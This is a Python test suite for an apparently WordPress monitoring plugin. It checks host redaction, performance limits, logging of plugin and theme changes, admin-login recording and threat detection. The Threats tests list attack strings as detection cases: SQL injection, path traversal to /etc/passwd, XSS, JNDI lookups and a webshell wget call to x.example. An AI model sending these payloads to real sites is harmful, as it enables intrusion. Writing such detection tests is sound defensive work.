            self.assertEqual(self.summary("dns", headers=headers), hidden)
        # A visitor who sends too much does not switch the protection off.
        self.assertEqual(self.summary("dns", data={"x": "y" * 1100000}), hidden)
        # Part of another name.
        self.assertEqual(self.summary("closed", "&x=mydb")[2], "db")

    def test_host_as_recorded(self):
        ip = ("203.0.113.77", "203.0.113.77.", "[2001:db8::7]",
              "3405803853", "0xcb007147", "0xCB.0.0x71.0x4d", "203.0.113.0x4d", "0313.0.0161.0115", "203.29005", "1.0x")
        cases = {
            **dict.fromkeys(ip, "ip"), "API.Example.com": "api.example.com", "api.example.com.": "api.example.com",
            "s3.eu-west-3.amazonaws.com": "s3.eu-west-3.amazonaws.com",
            "203.0.113.77.nip.io": "{redacted}.{redacted}.{redacted}.{redacted}.nip.io", "client-12345.example.com": "{redacted}.example.com",
            "9f8e7d6c5b4a39281706abcdef.example.com": "{redacted}.example.com", "abcdefabcdefabcdef1.example.com": "{redacted}.example.com",
            "a" * 41 + ".example.com": "{redacted}.example.com", "a" * 64 + ".example.com": None, "a_b.example.com": "a_b.example.com",
            "bücher.example": None, "ex%61mple.com": None, "a..b": None, "": None, "a b.com": None, ".".join(["1"] * 60) + ".com": None,
            "abcdefgh." * 27 + "abc.example": None, "abcdefgh." * 27 + "ab.example": "abcdefgh." * 27 + "ab.example",
        }
        found = json.loads(php(f"echo wp_json_encode( array_map( fn( $h ) => outgoing_host( $h ), json_decode( <<<'E'\n{json.dumps(list(cases))}\nE ) ) );"))
        self.assertEqual(dict(zip(cases, found)), cases)

    def test_host_sent_then_removed_by_a_plugin(self):
        self.assertEqual(self.summary("dns", "&test_changed=1", *multipart("link", "http://nowhere.invalid/")), (1, 1, "{request}", "dns"))

    def test_host_sent_in_a_pingback(self):
        # Anybody can send one. Its XML can write a name in many ways that a search of the text does not see.
        shell("grep -q jane-doe.example /etc/hosts || echo '127.0.0.1 jane-doe.example' >> /etc/hosts", "web")
        for source in ("http://&#106;ane-doe.example:8080/", "<![CDATA[http://jane-]]><![CDATA[doe.example:8080/]]>"):
            body = ("<?xml version='1.0'?><methodCall><methodName>pingback.ping</methodName><params>"
                    f"<param><value><string>{source}</string></value></param><param><value><string>{URL}/hello-world/</string></value></param>"
                    "</params></methodCall>")
            with self.subTest(source):
                e = recorded("/xmlrpc.php", body.encode(), {"Content-Type": "text/xml"})[1]
                self.assertEqual((e["route"], *(e.get(name) for name in self.FIELDS)), ("xmlrpc", 1, 1, "{request}", "connect"))

    def recorded_host(self, host, home="https://shop.example.com", **sent):
        """What is recorded of a host when these values were sent."""
        values = json.dumps({"HTTP_HOST": home.split("/")[2], **sent})
        return php(f"$_SERVER = json_decode( <<<'E'\n{values}\nE, true ) + $_SERVER; $_POST = array( 'x' => $_SERVER['x'] ?? '' );"
                   f"add_filter( 'option_home', fn() => '{home}' ); echo outgoing_host( '{host}' );")

    def test_parent_of_a_host_sent_by_the_visitor(self):
        self.assertEqual(self.recorded_host("api.jane-doe.example", x="jane-doe.example"), "{request}")
        self.assertEqual(self.recorded_host("api.jane-doe.example", HTTP_REFERER="https://www.jane-doe.example/"), "{request}")
        self.assertEqual(self.recorded_host("jane-doe.example", x="example"), "jane-doe.example")  # Two labels: nothing to look for.
        self.assertEqual(self.recorded_host("api.service.example", x="other.example"), "api.service.example")
        # Every visitor sends the name of the site, which would hide each of its neighbours.
        self.assertEqual(self.recorded_host("api.shop.example.com"), "api.shop.example.com")
        self.assertEqual(self.recorded_host("api.example.com"), "api.example.com")
        self.assertEqual(self.recorded_host("api.example.com", x="example.com"), "{request}")
        self.assertEqual(self.recorded_host("api.mail.shop.example.com", x="jane@mail.shop.example.com"), "{request}")

    def test_host_built_from_a_value_sent(self):
        host = "jane-dupont.myshopify.example"
        for sent in ({"x": "jane-dupont"}, {"x": "Jane-Dupont"}, {"x": "jane-dupont@example.org"}, {"x": '{"a":"\\u006aane-dupont"}'},
                     {"REQUEST_URI": "/?shop=jane-dupont"}, {"HTTP_X_SHOP": "jane-dupont"}):
            self.assertEqual(self.recorded_host(host, **sent), "{request}", sent)
        self.assertEqual(self.recorded_host("www." + host, x="jane-dupont"), "{request}")
        self.assertEqual(self.recorded_host("li.myshopify.example", x="li"), "{request}")
        # Sites are often named after a person: spaces, accents and signs are then changed.
        for sent in ("Jane Dupont", "jane_dupont", "jane+dupont", "Jane  &amp; Dupont",
                     "Jan\u00e9 Dupont", "JAN\u00c9-DUPONT", "Jane\u0301.Dupont", "Jan%C3%A9%20Dupont", "Jan%E9 Dupont",
                     # A byte that is not UTF-8, anywhere, does not switch the comparison off.
                     "Jan\u00e9 Dupont %FF", "%FF Jane\u0301 Dupont", "caf%E9 Jan\u00e9 Dupont",
                     # JSON: accents, two halves of one character, and a half alone, which nobody can read for certain.
                     '{"n":"Jan\\u00e9 Dupont"}', "Jane\\u0301 Dupont", "Jane\\u2019\\\\u00a0Dupont", "Jane\\ud83d\\ude00Dupont", "x\\ud83d"):
            self.assertEqual(self.recorded_host(host, x=sent), "{request}", sent)
        self.assertEqual(self.recorded_host(host, x="\\ud83d\\ude00 Jan\\u00e8s Dupont"), host)
        self.assertEqual(self.recorded_host("jane_dupont.myshopify.example", x="jane-dupont"), "{request}")
        self.assertEqual(self.recorded_host("_jane.service.example", x="_jane"), "{request}")
        for name in ("-", "_", "_a"):  # Nothing to look for.
            self.assertEqual(self.recorded_host(f"{name}.service.example", x="b - _ a"), f"{name}.service.example")
        # Known limits: only the whole word.
        self.assertEqual(self.recorded_host("joerg-mueller.myshopify.example", x="J\u00f6rg M\u00fcller"), "joerg-mueller.myshopify.example")
        for sent in ("jane", "dupont", "janedupont", "jane-dupont-2", "jane-dupont-shop", "my-jane-dupont"):
            self.assertEqual(self.recorded_host(host, x=sent), host)
        self.assertEqual(self.recorded_host("jane-dupont.example", x="jane-dupont"), "jane-dupont.example")  # Known limit: two labels.
        # Ordinary words say nothing about the visitor, nor do the headers that every browser sends.
        self.assertEqual(self.recorded_host("api.service.example", x="api"), "api.service.example")
        self.assertEqual(self.recorded_host("fr.service.example", HTTP_ACCEPT_LANGUAGE="fr,en;q=0.5", HTTP_SEC_FETCH_SITE="none"), "fr.service.example")

    def cost(self, name, prepare, run, jit=1):
        """Milliseconds, bytes of memory and result of some PHP code. Without "jit", patterns that start again from each letter show."""
        ms, memory, result = json.loads(php(f"""
            ini_set( 'pcre.jit', '{jit}' );
            {prepare}
            $before = memory_get_usage();
            function_exists( 'memory_reset_peak_usage' ) && memory_reset_peak_usage();
            $start  = hrtime( true );
            $result = {run};
            echo wp_json_encode( array( ( hrtime( true ) - $start ) / 1e6, memory_get_peak_usage() - $before, $result ) );"""))
        print(f"{ms:.0f} ms, {memory / 1048576:.1f} MB: {run.split("(")[0]}, {name[:60]!r}, jit={jit}")
        return ms, memory, result

    # Marks that ICU puts in order: the time it takes grows with the square of their number.
    MARKS = ("\u0f73", "\u20d0\u1dce")

    def test_cost_of_comparing_a_host(self):
        # At the limit of size, with what costs most: accents, signs and beginnings of the name. The memory must stay under what is asked to be free.
        # The size is a multiple of six, which keeps the marks whole.
        for text in ("\u00e9", "e\u0301", "jane ", "jane-", "%C3%A9", " ", "\\xE9", "\u0281", "\\xF7", *self.MARKS, "\\\\u00e9", "%252525C3%252525A9"):
            with self.subTest(text):
                ms, memory, host = self.cost(text, f"$_POST = array( 'x' => substr( str_repeat( \"{text}\", 500000 ), 0, 499998 ) );",
                                             "outgoing_host( 'jane-dupont.myshopify.example' )")
                self.assertEqual(host, "jane-dupont.myshopify.example")
                self.assertLess(ms, 500)
                self.assertLess(memory, 8388608)

    def test_cost_with_many_different_characters(self):
        nested = "%252525C3%252525A9 "  # Decoded several times: everything is compared again each time.
        cases = {
            "all different": "for ( $i = 0x0800; strlen( $x ) < 499000; $i++ ) { $x .= mb_chr( $i ); }",
            "below U+3000": "while ( strlen( $x ) < 470000 ) { for ( $i = 0x80; $i < 0x3000; $i++ ) { $x .= mb_chr( $i ); } }",
            # What is remembered is full before the character that comes back.
            "then one": "for ( $i = 0x370; $i < 0x370 + 4200; $i++ ) { $x .= mb_chr( $i ); } $x .= str_repeat( mb_chr( 0xE9 ), 240000 );",
        }
        for name, code in cases.items():
            with self.subTest(name):
                ms, memory, host = self.cost(name, f"$x = '{nested}'; {code} $_POST = array( 'x' => $x );", "outgoing_host( 'jane-dupont.myshopify.example' )")
                self.assertEqual(host, "jane-dupont.myshopify.example")
                self.assertLess(ms, 900)
                self.assertLess(memory, 8388608)
        # No accent is missed among the characters that are not looked at.
        self.assertEqual(php("for ( $i = 0x80; $i < 0x110000; $i++ ) { $c = (string) mb_chr( $i );"
                             "$plain = remove_accents( $c, 'en_US' );"
                             "if ( $plain !== without_accents( $c ) && preg_match( '/[a-z]/i', $plain ) ) { echo dechex( $i ), ' '; } }"), "")

    def test_cost_of_many_backslashes(self):
        for jit in (0, 1):
            ms, _, host = self.cost("backslashes", "$_POST = array( 'x' => str_repeat( chr( 92 ), 100000 ) . ' u0061' );",
                                    "outgoing_host( 'jane-dupont.myshopify.example' )", jit)
            self.assertEqual(host, "jane-dupont.myshopify.example")
            self.assertLess(ms, 500)

    def test_cost_of_a_long_host(self):
        # The time grows with the length of the name too: longer ones are refused before any comparison.
        for host, sent, limit in (("a-" * 30 + "b." * 600 + "example", "a ", 50), (("a-" * 30 + "b.") * 3 + "abcdef.shop.example", "a ", 1000),
                                  (("a-" * 30 + "b.") * 3 + "abcdef.shop.example", "a" + " " * 1000, 1000)):
            for jit in (0, 1):
                ms, _, found = self.cost(f"{len(host)} bytes", f"$_POST = array( 'x' => str_repeat( '{sent}', {500000 // len(sent)} ) );",
                                             f"outgoing_host( '{host}' )", jit)
                self.assertNotEqual(found, "{request}")
                self.assertEqual(found is None, len(host) > 253)
                self.assertLess(ms, limit)

    def test_cost_of_masking_a_message(self):
        for text in (*self.MARKS, "\u00e9"):
            with self.subTest(text):
                ms, _, found = self.cost(text, f"$_POST = array( 'x' => substr( str_repeat( \"{text}\", 21000 ), 0, 63000 ) );",
                                          "mask_message( 'Client Dupont unknown' )")
                self.assertEqual(found, "Client Dupont unknown")
                self.assertLess(ms, 300)
        # Letters that are all different, in a script with spaces, and a value that has four forms.
        ms, _, found = self.cost("all different", "$x = '%2525C3%2525A9 &eacute; '; for ( $i = 0x1200; strlen( $x ) < 63000; $i++ ) { $x .= mb_chr( $i ); }"
                                 "$_POST = array( 'x' => $x );", "mask_message( 'Client Dupont unknown' )")
        self.assertLess(ms, 300)

    def test_cost_of_comparing_correspondents(self):
        mailer = ("foreach ( array( 'PHPMailer', 'Exception' ) as $file ) { require_once ABSPATH . WPINC . \"/PHPMailer/$file.php\"; }"
                  "$GLOBALS['phpmailer'] = new \\PHPMailer\\PHPMailer\\PHPMailer( true ); $GLOBALS['phpmailer']->addAddress( 'b@example.com' );")
        run = "names_a_correspondent( $text, array( 'b@example.com' ) )"
        for text in (*self.MARKS, "x", "x@", "@x"):
            for jit in (0, 1):
                with self.subTest(text, jit=jit):
                    ms, _, found = self.cost(text, f"{mailer} $text = substr( str_repeat( \"{text}\", 65000 ), 0, 63000 ) . ' @y z';", run, jit)
                    self.assertFalse(found)
                    self.assertLess(ms, 300)
        # The name of the sender, which a contact form often lets the visitor choose.
        for name in (*self.MARKS, "@a", "a "):
            for jit in (0, 1):
                with self.subTest(name, jit=jit):
                    ms = self.cost(name, f"{mailer} $text = str_repeat( 'b ', 32000 );"
                                   f"$GLOBALS['phpmailer']->FromName = substr( str_repeat( \"{name}\", 60000 ), 0, 60000 );", run, jit)[0]
                    self.assertLess(ms, 300)

    def test_encoded_host_sent_by_the_visitor(self):
        name = "jane-doe.example"
        escaped = "".join(f"\\u{ord(c):04x}" for c in name)
        field = json.dumps({"a": name}).replace("j", "\\u006A")
        for sent in (field, field.replace("\\", "\\\\").replace('"', '\\"'),  # The second as WordPress gives it, with slashes.
                     escaped, json.dumps({"a": escaped}), urllib.parse.quote(escaped), "&#106;ane-doe&period;example", "%256aane-doe.example"):
            with self.subTest(sent):
                self.assertEqual(self.recorded_host(name, x=sent), "{request}")

    def test_large_body_hides_every_host(self):
        # Reading more would take memory and time from the site.
        body = json.dumps({"x": ["y" * 100] * 700}).encode()
        self.assertEqual(self.summary("dns", data=body, headers={"Content-Type": "application/json"}), (1, 1, "{request}", "dns"))
        self.assertEqual(self.summary("dns", data=body[:60000], headers={"Content-Type": "application/json"}), (1, 1, "nowhere.invalid", "dns"))

    def test_after_a_memory_error(self):
        # Comparing takes several times the size of what was sent: a second error would skip the shutdown functions of other plugins.
        before = last_id()
        body = visit("/?test_call=closed&test_memory=global&test_reader=1", {"x": "y" * 250000})[2]
        self.assertTrue("last=1:Allowed memory size" in body, "the next function did not run")
        found = events(before)
        self.assertEqual([(e.get("fatal"), e.get("http_call_host")) for e in found], [(True, "{request}")])

    def test_large_form_removed_by_a_plugin(self):
        # Only a mark is kept of a form this large: any host counts as sent.
        self.assertEqual(self.summary("dns", "&test_changed=1", {"x": "y" * 300000}), (1, 1, "{request}", "dns"))

    def test_odd_answers(self):
        # Another plugin can fire these hooks with anything: the call is counted, and nothing breaks.
        for answer in ("new \\stdClass()", "null", "'x'", "array( 'response' => new \\stdClass() )", "array( 'response' => array( 'code' => array() ) )"):
            with self.subTest(answer):
                self.assertEqual(json.loads(php("start_outgoing_call( false );"
                                                f"do_action( 'http_api_debug', {answer}, 'response', '', array( 'blocking' => true ), 'http://web/' );"
                                                "echo wp_json_encode( array( Request_State::$calls, Request_State::$calls_failed ) );")), [1, 0])

    def test_own_host_is_shown(self):
        # Every visitor sends it, and it says nothing about them.
        self.assertEqual(php("add_filter( 'option_home', fn() => 'https://shop.example.com/a' ); $_SERVER['HTTP_REFERER'] = 'https://shop.example.com/';"
                             "echo outgoing_host( 'shop.example.com' );"), "shop.example.com")

    def test_database_time(self):
        self.assertNotIn("db_ms", recorded("/")[1])
        wp("config", "set", "SAVEQUERIES", "true", "--raw")
        try:
            time.sleep(3)
            e = recorded("/")[1]
            self.assertTrue(0 < e["db_ms"] <= e["duration_ms"], e)
            # Query Monitor adds its own keys to each query. Another plugin may leave anything there.
            cases = {
                "array( array( 'SELECT 1', 0.25, 'f', 1.5, array(), 'trace' => 1, 'result' => 2 ), array( 'SELECT 2', 0.5 ) )": {"db_ms": 750},
                "array( 'x', array( 'SELECT 1' ), array( 'SELECT 1', 'y' ), array( 'SELECT 1', -5 ) )": {"db_ms": 0}, "array()": [], "null": []}
            for queries, expected in cases.items():
                self.assertEqual(json.loads(php(f"$wpdb->queries = {queries}; echo wp_json_encode( database_time() );")), expected)
        finally:
            wp("config", "delete", "SAVEQUERIES")
            time.sleep(3)


class SiteChanges(unittest.TestCase):
    PACKAGES = "/var/www/html/wp-content/test-packages"

    @classmethod
    def setUpClass(cls):
        shell(f"mkdir -p {cls.PACKAGES}")
        for name, files in {
            "shop": {"shop/shop.php": "<?php /** Plugin Name: Shop */"},
            "mall": {"mall/mall.php": "<?php /** Plugin Name: Mall */"},
            "a-theme": {"a-theme/style.css": "/* Theme Name: A theme */", "a-theme/index.php": "<?php"},
        }.items():
            data = io.BytesIO()
            with zipfile.ZipFile(data, "w") as z:
                for file, text in files.items():
                    z.writestr(file, text)
            shell(f"base64 -d > {cls.PACKAGES}/{name}.zip", stdin=base64.b64encode(data.getvalue()).decode())

    @classmethod
    def tearDownClass(cls):
        wp("plugin", "deactivate", "shop", "mall", check=False)
        wp("plugin", "delete", "shop", "mall", check=False)
        wp("theme", "delete", "a-theme", check=False)
        for user in ("new-admin", "second-admin"):
            wp("user", "delete", user, "--yes", check=False)
        shell(f"rm -rf {cls.PACKAGES}")

    def setUp(self):
        self.before = last_id()

    def seen(self):
        found = changes(self.before)
        self.before = last_id()
        return found

    def install(self, *names):
        for name in names:
            wp("plugin", "install", f"{self.PACKAGES}/{name}.zip", "--force")
        self.before = last_id()

    def test_plugin_with_wp_cli(self):
        wp("plugin", "delete", "shop", check=False)
        self.before = last_id()
        wp("plugin", "install", f"{self.PACKAGES}/shop.zip")
        self.assertEqual(self.seen(), [("plugin_installed", "shop", "ok")])
        wp("plugin", "install", f"{self.PACKAGES}/shop.zip", check=False)  # Its folder already exists.
        self.assertIn(self.seen(), ([("plugin_installed", None, "failed")], []))
        before = last_id()
        wp("plugin", "activate", "shop")
        self.assertEqual([e["event_name"] for e in events(before)], ["site_change"])  # No "request" for a command.
        self.assertEqual(self.seen(), [("plugin_activated", "shop", None)])
        wp("plugin", "deactivate", "shop")
        self.assertEqual(self.seen(), [("plugin_deactivated", "shop", None)])
        wp("plugin", "delete", "shop")
        self.assertIn(self.seen(), ([("plugin_deleted", "shop", "ok")], []))  # Some versions of WP-CLI delete the folder themselves.

    def test_plugin_in_the_administration(self):
        self.install("shop")
        admin = Browser().log_in("test-admin")
        page = admin("/wp-admin/plugins.php")[2]
        link = re.search(r'href="(plugins\.php\?action=activate[^"]*shop[^"]*)"', page)[1].replace("&amp;", "&")
        before = self.before = last_id()
        self.assertEqual(admin("/wp-admin/" + link)[0], 302)
        self.assertEqual([e["event_name"] for e in events(before)], ["request", "site_change"])
        self.assertEqual(self.seen(), [("plugin_activated", "shop", None)])
        php("deactivate_plugins( 'shop/shop.php' );")
        self.assertEqual(self.seen(), [("plugin_deactivated", "shop", None)])
        php("require_once ABSPATH . 'wp-admin/includes/file.php'; delete_plugins( array( 'shop/shop.php' ) );")
        self.assertEqual(self.seen(), [("plugin_deleted", "shop", "ok")])

    def upgrade(self, kind, packages, single=False):
        """Updates from local packages, as WordPress does; returns the changes recorded."""
        full_name = lambda n: f"{n}/{n}.php" if kind == "plugin" else n
        names = [full_name(n) for n in packages]
        response = {full_name(n): {"slug": n, "theme": n, "package": f"{self.PACKAGES}/{p}.zip", "new_version": "2"} for n, p in packages.items() if p}
        cast = "(object)" if kind == "plugin" else ""
        php(f"""
            require_once ABSPATH . 'wp-admin/includes/admin.php';
            require_once ABSPATH . 'wp-admin/includes/class-wp-upgrader.php';
            $updates = (object) array( 'response' => array_map( fn( $u ) => {cast} $u, json_decode( '{json.dumps(response)}', true ) ) );
            add_filter( 'pre_site_transient_update_{kind}s', fn() => $updates );
            $names    = json_decode( '{json.dumps(names)}', true );
            $upgrader = new \\{kind.title()}_Upgrader( new \\Automatic_Upgrader_Skin() );
            {'$upgrader->upgrade( $names[0] );' if single else '$upgrader->bulk_upgrade( $names );'}""")
        return self.seen()

    def test_plugin_updates(self):
        self.install("shop", "mall")
        self.assertEqual(self.upgrade("plugin", {"shop": "shop"}), [("plugin_updated", "shop", "ok")])
        self.assertEqual(self.upgrade("plugin", {"shop": "shop"}, single=True), [("plugin_updated", "shop", "ok")])
        self.assertEqual(self.upgrade("plugin", {"shop": "absent"}), [("plugin_updated", "shop", "failed")])
        # WordPress only gives the last result.
        self.assertEqual(self.upgrade("plugin", {"shop": "absent", "mall": "mall"}), [("plugin_updated", "shop", None), ("plugin_updated", "mall", None)])
        # Already up to date: nothing happened.
        self.assertEqual(self.upgrade("plugin", {"shop": None}), [])

    def test_failed_installation(self):
        self.install("shop")
        php(f"""
            require_once ABSPATH . 'wp-admin/includes/admin.php';
            require_once ABSPATH . 'wp-admin/includes/class-wp-upgrader.php';
            ( new \\Plugin_Upgrader( new \\Automatic_Upgrader_Skin() ) )->install( '{self.PACKAGES}/shop.zip' );""")  # Its folder already exists.
        self.assertEqual(self.seen(), [("plugin_installed", None, "failed")])

    def test_themes(self):
        current = wp("option", "get", "stylesheet")
        wp("theme", "install", f"{self.PACKAGES}/a-theme.zip")
        self.assertEqual(self.seen(), [("theme_installed", "a-theme", "ok")])
        self.assertEqual(self.upgrade("theme", {"a-theme": "a-theme"}), [("theme_updated", "a-theme", "ok")])
        self.assertEqual(self.upgrade("theme", {"a-theme": "absent"}), [("theme_updated", "a-theme", "failed")])
        self.assertEqual(self.upgrade("theme", {"a-theme": None}), [])
        try:
            wp("theme", "activate", "a-theme")
            self.assertEqual(self.seen(), [("theme_switched", "a-theme", None)])
        finally:
            wp("theme", "activate", current)
        self.assertEqual(self.seen(), [("theme_switched", current, None)])
        php("require_once ABSPATH . 'wp-admin/includes/admin.php'; delete_theme( 'a-theme' );")
        self.assertEqual(self.seen(), [("theme_deleted", "a-theme", "ok")])

    def test_wordpress_itself(self):
        finished = "note_upgrade( new \\stdClass(), array( 'action' => 'update', 'type' => 'core' ) );"
        php(finished)
        self.assertEqual(self.seen(), [("core_updated", None, "failed")])
        php("remove_all_actions( '_core_updated_successfully' ); do_action( '_core_updated_successfully', '7.2' );" + finished)
        self.assertEqual(self.seen(), [("core_updated", None, "ok")])
        # Translations come with every update.
        php("note_upgrade( new \\stdClass(), array( 'action' => 'update', 'type' => 'translation', 'bulk' => true ) );")
        self.assertEqual(self.seen(), [])

    def test_new_administrator(self):
        added = [("administrator_added", None, None)]
        php("wp_insert_user( array( 'user_login' => 'new-admin', 'user_pass' => 'x', 'role' => 'administrator' ) );")
        self.assertEqual(self.seen(), added)
        user = "$user = new \\WP_User( get_user_by( 'login', 'new-admin' )->ID ); "
        php(user + "$user->set_role( 'administrator' );")  # Already is.
        php(user + "$user->set_role( 'editor' ); $user->add_role( 'author' );")
        self.assertEqual(self.seen(), [])
        php(user + "$user->add_role( 'administrator' );")
        self.assertEqual(self.seen(), added)
        php(user + "$user->set_role( 'editor' ); $user->set_role( 'administrator' );")
        self.assertEqual(self.seen(), added)

    def test_file_editor(self):
        admin, editor = Browser().log_in("test-admin"), Browser().log_in("test-editor")
        fields = {"action": "edit-theme-plugin-file", "plugin": "neighbour-plugin/neighbour-plugin.php", "file": "neighbour-plugin/server.php",
                  "newcontent": "x"}
        self.before = last_id()
        for browser in (editor, visit):
            browser("/wp-admin/admin-ajax.php", fields)
            browser("/wp-admin/plugin-editor.php", fields)
        self.assertEqual(self.seen(), [])
        admin("/wp-admin/admin-ajax.php", fields)  # Refused for lack of a nonce, but asked for.
        self.assertEqual(self.seen(), [("file_editor_used", "neighbour-plugin", None)])
        admin("/wp-admin/plugin-editor.php", fields)
        self.assertEqual(self.seen(), [("file_editor_used", "neighbour-plugin", None)])
        theme = wp("option", "get", "stylesheet")
        self.before = last_id()
        admin("/wp-admin/theme-editor.php", {"theme": theme, "file": "style.css", "newcontent": "x"})
        self.assertEqual(self.seen(), [("file_editor_used", theme, None)])
        # A name that is not on the site comes from the request alone.
        for name in ("jane-doe/x.php", "../../jane-doe", "", "."):
            admin("/wp-admin/admin-ajax.php", {**fields, "plugin": name})
            self.assertEqual(self.seen(), [("file_editor_used", None, None)])
        admin("/wp-admin/plugin-editor.php")
        self.assertEqual(self.seen(), [])

    def test_twenty_at_most(self):
        php("for ( $i = 1; $i <= 25; $i++ ) { do_action( 'activated_plugin', \"p$i/p.php\", false ); }")
        self.assertEqual(self.seen(), [("plugin_activated", f"p{n}", None) for n in range(1, 21)])

    def test_odd_values(self):
        # Other plugins fire these hooks too, with anything. Called directly, as the functions of WordPress would fail before ours.
        php("""
            foreach ( array( null, array(), 'jane doe/x.php', '..', '.hidden/x.php', 'a..b/x.php', str_repeat( 'a', 101 ) . '/x.php', "a\n" ) as $name ) {
                note_plugin_activated( $name );
            }
            note_plugin_activated( 'hello.php' );
            note_upgrade( null );
            note_upgrade( null, 'x' );
            note_upgrade( null, array( 'type' => 'plugin', 'action' => 'update', 'bulk' => true, 'plugins' => null ) );
            note_role( 1 );
            note_theme_switched( 'jane doe' );""")
        self.assertEqual(self.seen(), [("plugin_activated", None, None)] * 8 + [("plugin_activated", "hello.php", None), ("theme_switched", None, None)])

    def test_nothing_while_the_table_is_locked(self):
        try:
            with lock(f"{TABLE} READ"):
                self.assertLess(timed(php, "do_action( 'activated_plugin', 'a/a.php' );")[0], 10)
        finally:
            shell(f"rm -f {UPLOADS}/pause")
        self.assertEqual(self.seen(), [])


class AdminLogins(unittest.TestCase):
    def log_in(self, name, **headers):
        before = last_id()
        Browser().log_in(name)
        return [e for e in events(before) if e["event_name"] != "request"]

    def tearDown(self):
        wp("option", "update", "centobs_admin_logins", "0")
        wp("user", "remove-cap", "test-editor", "manage_options", check=False)

    def test_off_by_default(self):
        self.assertEqual(self.log_in("test-admin"), [])

    def test_only_administrators(self):
        wp("option", "update", "centobs_admin_logins", "1")
        found = self.log_in("test-admin")
        self.assertEqual(len(found), 1)
        self.assertRegex(found[0].pop("@timestamp"), r"Z$")
        self.assertEqual(found, [{"schema_version": 1, "event_name": "admin_login", "route": "login"}])
        self.assertEqual(self.log_in("test-editor"), [])
        # What counts is the right, not the name of the role.
        wp("user", "add-cap", "test-editor", "manage_options")
        self.assertEqual([e["event_name"] for e in self.log_in("test-editor")], ["admin_login"])

    def test_listed_address(self):
        wp("option", "update", "centobs_admin_logins", "1")
        self.assertEqual(set_ip_list(), "ok")
        try:
            before = last_id()
            self.assertEqual(Browser()("/wp-login.php", {"log": "test-admin", "pwd": test_password()}, {"X-Test-Ip": "45.10.0.3"})[0], 302)
            self.assertEqual([e["ip_reputation"] for e in events(before) if e["event_name"] == "admin_login"], ["suspicious"])
        finally:
            php("set_ip_list_enabled( false );")

    def test_odd_calls(self):
        # Other plugins fire this hook too, sometimes without the account.
        wp("option", "update", "centobs_admin_logins", "1")
        self.assertEqual(php("do_action( 'wp_login', 'test-admin' ); do_action( 'wp_login', 'test-admin', 1 );"
                             "echo Request_State::$admin_login ? 'yes' : 'no';"), "no")


class Threats(unittest.TestCase):
    BROWSER = {"User-Agent": "Mozilla/5.0 (X11; Linux x86_64) Firefox/140.0"}

    def test_categories(self):
        cases = [
            ("/?id=1%20UNION%20ALL%20SELECT%201,2", "sql_injection"), ("/?id=1+union+select+user", "sql_injection"),
            ("/?id=1%2527%2520or%25201%253D1", "sql_injection"), ("/?s=%27+UNION+ALL+SELECT+1,2--+-", "sql_injection"),
            ("/?s='+or+'a'='a'--", "sql_injection"),
            ("/?f=../../../etc/passwd", "path_traversal"), ("/?f=..%252f..%252f..%252fetc%252fpasswd", "path_traversal"),
            ("/?f=..%c0%af..%c0%afetc", "path_traversal"), ("/?f=C:/Windows/win.ini", "path_traversal"), ("/?f=..%5c..%5cx", "path_traversal"),
            ("/?q=%3Cscript%3Ealert(1)%3C/script%3E", "xss"), ("/?q=%3Cimg%20src=x%20onerror=alert(1)%3E", "xss"),
            ("/?c=whoami", "webshell"), ("/?c=wget+http://x.example/a", "webshell"), ("/wso.php", "webshell"),
            ("/?x=${jndi:ldap://x.example/a}", "jndi"), ("/?x=$%7Bjndi:ldap://x.example/a%7D", "jndi"),
            ("/?n={{7*7}}", "code_injection"), ("/?n=%24%7B%40java.lang.Runtime%7D", "code_injection"),
            ("/.git/config", "enumeration"), ("/.env", "enumeration"), ("/wp-config.php.bak", "enumeration"),
            ("/?author=1", "enumeration"), ("/wp-json/wp/v2/users", "enumeration"),
        ]
        for path, expected in cases:
            with self.subTest(path):
                self.assertEqual(recorded(path)[1].get("threat"), expected)

    def test_scanners(self):
        for agent in ("sqlmap/1.8#stable", "Mozilla/5.0 (Nikto/2.5)", "WPScan v3.8", "Fuzz Faster U Fool v2"):
            self.assertEqual(recorded("/hello-world/", headers={"User-Agent": agent})[1].get("threat"), "scanner")

    def test_patterns_alone(self):
        shell("cat > /tmp/threat-cases.php", stdin=(HERE / "threat-cases.php").read_text())
        for jit in (0, 1):
            out = compose("exec", "-T", "cli", "php", "-d", f"pcre.jit={jit}", "/tmp/threat-cases.php",
                          f"/var/www/html/wp-content/plugins/{SLUG}/includes/threats.php", check=False)
            self.assertTrue(out.endswith("all good"), out[-1500:])

    def test_can_be_turned_off(self):
        try:
            wp("option", "update", "centobs_detect_threats", "0")
            self.assertNotIn("threat", recorded("/.env")[1])
        finally:
            wp("option", "update", "centobs_detect_threats", "1")
        self.assertEqual(recorded("/.env")[1]["threat"], "enumeration")

    def test_ordinary_visits(self):
        for path in ("/", "/hello-world/", "/?s=python+tutorial", "/?s=select+a+union+member", "/wp-json/wp/v2/posts/1", "/wp-json/wp/v2/users/1",
                     "/?utm_source=letter&utm_medium=email", "/wp-login.php?redirect_to=http%3A%2F%2F127.0.0.1%2Fwp-admin%2F&reauth=1",
                     "/environment/", "/?q=wget+tutorial", "/?query=whoami", "/?term=union+all+select", "/?c=id", "/?utm_source=${src}",
                     "/wp-login.php?redirect_to=http%3A%2F%2F127.0.0.1%2Fwp-admin%2Fedit.php%3Fauthor%3D1"):
            with self.subTest(path):
                self.assertNotIn("threat", recorded(path, headers=self.BROWSER)[1])

    def test_author_address_with_plain_permalinks(self):
        wp("option", "update", "permalink_structure", "")
        try:
            self.assertNotIn("threat", recorded("/?author=1", headers=self.BROWSER)[1])
        finally:
            wp("option", "update", "permalink_structure", "/%postname%/")

    def test_administrator_listing_accounts(self):
        self.assertNotIn("threat", recorded("/wp-admin/edit.php?author=1", browser=Browser().log_in("test-admin"))[1])

    def test_huge_address(self):
        seconds, (code, _) = timed(recorded, "/?a=" + "%3Cimg%20" * 700)
        self.assertEqual(code, 200)
        self.assertLess(seconds, 5)


# A host that does not grant the DROP privilege, which TRUNCATE needs too.
NO_DROP = """<?php
add_filter( 'query', fn( $q ) => preg_match( '/^(DROP|TRUNCATE) TABLE/', $q ) ? 'DROP TABLE forbidden' : $q );"""


def set_ip_list(ipsum=None, filler=12000):
    """Puts a local list in place and updates; returns the result."""
    scores = (("45.10.0.1", 5), ("45.10.0.2", 3), ("45.10.0.3", 2), ("45.10.0.4", 1), ("10.1.2.3", 9))
    text = "# IPsum\n" + "".join(f"{ip}\t{n}\n" for ip, n in scores) + "".join(f"46.{i >> 8}.{i & 255}.9\t1\n" for i in range(filler))
    shell("mkdir -p wp-content/test-lists && cat > wp-content/test-lists/ipsum.txt", stdin=text if ipsum is None else ipsum)
